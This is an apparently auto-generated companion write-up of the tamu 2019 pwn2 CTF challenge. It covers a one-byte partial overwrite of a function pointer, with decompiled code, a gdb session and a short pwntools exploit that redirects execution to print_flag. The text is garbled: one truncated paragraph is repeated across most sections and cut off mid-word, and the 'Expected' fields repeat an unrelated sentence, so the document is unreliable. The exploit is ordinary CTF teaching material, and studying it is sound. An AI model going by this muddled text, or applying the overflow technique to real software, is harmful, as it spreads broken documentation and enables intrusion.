# tamu 2019 pwn2

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-BCA6AE1C25687907`
> Repository: guyinatuxedo/nightmare
> Original path: modules/15-partial_overwrite/tamu19_pwn2/readme.md
> Source: https://github.com/guyinatuxedo/nightmare/blob/c1d643aeade6893944fea413694dbd46f56fa197/modules/15-partial_overwrite/tamu19_pwn2/readme.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: reverse_engineering

**Category:** `reverse_engineering`
**Subcategory:** `decompilation`
**Platform:** Unknown
**Difficulty:** 

## Description

When we take a look at the main function in Ghidra, we see this: So we can see that it calls gets to scan in data into input (so we have one buffer overflow bug there). Before returning it passes our input to the select_func function: So we can see here, it makes an indirect call of the instruction pointer stored in functionCall. It is initialized to the function two, and if our input starts with one\x00 it will be changed to the address of the function one. The first 0x1f (31) bytes of our input passed in as an argument in copied to the char buffer input, which can only hold 30 bytes. This gives us a one byte overflow, which will allow us to overwrite the least significant byte of functionC

## Concept

When we take a look at the main function in Ghidra, we see this: So we can see that it calls gets to scan in data into input (so we have one buffer overflow bug there). Before returning it passes our input to the select_func function: So we can see here, it makes an indirect call of the instruction pointer stored in functionCall. It is initialized to the function two, and if our input starts with one\x00 it will be changed to the address of the function one. The first 0x1f (31) bytes of our input passed in as an argument in copied to the char buffer input, which can only hold 30 bytes. This gives us a one byte overflow, which will allow us to overwrite the least significant byte of functionC

## Objective

Reproduce the documented solution for tamu 2019 pwn2 and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Reversing
- Reversing (command 2)
- Reversing (command 3)
- Exploitation

## Tools

python, pwntools, gdb, checksec, file, ghidra

## Phases

### analysis: Reversing

When we take a look at the main function in Ghidra, we see this: So we can see that it calls gets to scan in data into input (so we have one buffer overflow bug there). Before returning it passes our input to the select_func function: So we can see here, it makes an indirect call of the instruction pointer stored in functionCall. It is initialized to the function two, and if our input starts with one\x00 it will be changed to the address of the function one. The first 0x1f (31) bytes of our inpu

Documented artifact:
/* WARNING: Function: __x86.get_pc_thunk.bx replaced with injection: get_pc_thunk_bx */

undefined4 main(void)

{
  char input [31];
 
  setvbuf(stdout,(char *)0x2,0,0);
  puts("Which function would you like to call?");
  gets(input);
  select_func(input);
  return 0;
}

**Expected:** we see this: So we can see that it calls gets to scan in data into input (so we have one buffer overflow bug there).

### analysis: Reversing (command 2)

When we take a look at the main function in Ghidra, we see this: So we can see that it calls gets to scan in data into input (so we have one buffer overflow bug there). Before returning it passes our input to the select_func function: So we can see here, it makes an indirect call of the instruction pointer stored in functionCall. It is initialized to the function two, and if our input starts with one\x00 it will be changed to the address of the function one. The first 0x1f (31) bytes of our inpu

Documented artifact:
/* WARNING: Function: __x86.get_pc_thunk.bx replaced with injection: get_pc_thunk_bx */

void select_func(char *param_1)

{
  int cmp;
  char input [30];
  undefined *functionCall;
 
  strncpy(input,param_1,0x1f);
  cmp = strcmp(input,"one");
  functionCall = two;
  if (cmp == 0) {
    functionCall = one;
  }
  (*(code *)functionCall)();
  return;
}

**Expected:** we see this: So we can see that it calls gets to scan in data into input (so we have one buffer overflow bug there).

### analysis: Reversing (command 3)

When we take a look at the main function in Ghidra, we see this: So we can see that it calls gets to scan in data into input (so we have one buffer overflow bug there). Before returning it passes our input to the select_func function: So we can see here, it makes an indirect call of the instruction pointer stored in functionCall. It is initialized to the function two, and if our input starts with one\x00 it will be changed to the address of the function one. The first 0x1f (31) bytes of our inpu

Documented artifact:
00010791 8d 83 f5        LEA        EAX,[0xffffe6f5 + EBX]=>two
                 e6 ff ff
        00010797 89 45 f4        MOV        dword ptr [EBP + functionCall],EAX=>two
        0001079a 83 ec 04        SUB        ESP,0x4
        0001079d 6a 1f           PUSH       0x1f
        0001079f ff 75 08        PUSH       dword ptr [EBP + param_1]
        000107a2 8d 45 d6        LEA        EAX=>input,[EBP + -0x2a]
        000107a5 50              PUSH       EAX
        000107a6 e8 a5 fd        CALL       strncpy                                          char * strncpy(char * __dest, ch
                 ff ff

**Expected:** we see this: So we can see that it calls gets to scan in data into input (so we have one buffer overflow bug there).

### exploitation: Exploitation

So we have a one byte overflow for the least significant byte of the function pointer that is called. Let's take a closer look at the address we are calling, and the address of print_flag: So we can see that we were able to overwrite the least significant byte with 0x31. The address that it is initialized to is 0x565556ad, and the address we want to set it to is 0x565556d8 (for print_flag). The difference between these two is just the least significant byte. So we can just overwrite the least si

**Expected:** gef➤  pie b *0x7d4
gef➤  pie run
Stopped due to shared library event (no libraries added or removed)
Which function would you like to call?
1111111111111111111111111111111

Breakpoint 1, 0x565557d4 in select_func ()
[+] base address 0x56555000
[ Legend: Modified register | Code | Heap | Stack | String ]
───────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────── registers ────
$eax   : 0x56555631  →   add BYTE PTR [eax], al
$ebx   : 0x56556fb8  →  0x00001ec0
$ecx   : 0x6f      
$edx   : 0xffffd09e  →  "1111111111111111111111111111111VUV"
$esp   : 0xffffd090  →  0x00000000
$ebp   : 0xffffd0c8  →  0xffffd108  →  0x00000000
$esi   : 0xf7fb5000  →  0x001dbd6c
$edi   : 0xf7fb5000  →  0x001dbd6c
$eip   : 0x565557d4  →   call eax
$eflags: [zero carry PARITY adjust SIGN trap INTERRUPT direction overflow resume virtualx86 identi

### exploitation: Exploit

Putting it all together, we have the following exploit: When we run it: Just like that, we got the flag!

```text
from pwn import *

# Declare the target
target = process('./pwn2')
#gdb.attach(target, gdbscript='pie b *0x7bc')

# Make and send the payload
payload = "0"*0x1e + "\xd8"
target.sendline(payload)

target.interactive()
```

### exploitation: Exploit (command 2)

Putting it all together, we have the following exploit: When we run it: Just like that, we got the flag!

```bash
python exploit.py
[+] Starting local process './pwn2': pid 11453
[*] Switching to interactive mode
Which function would you like to call?
This function is still under development.
<REDACTED_FLAG>

[*] Got EOF while reading in interactive
```

## Source

- Repository: `guyinatuxedo/nightmare`
- Path: `modules/15-partial_overwrite/tamu19_pwn2/readme.md`
- Commit: `c1d643aeade6893944fea413694dbd46f56fa197`
- URL: https://github.com/guyinatuxedo/nightmare/blob/c1d643aeade6893944fea413694dbd46f56fa197/modules/15-partial_overwrite/tamu19_pwn2/readme.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
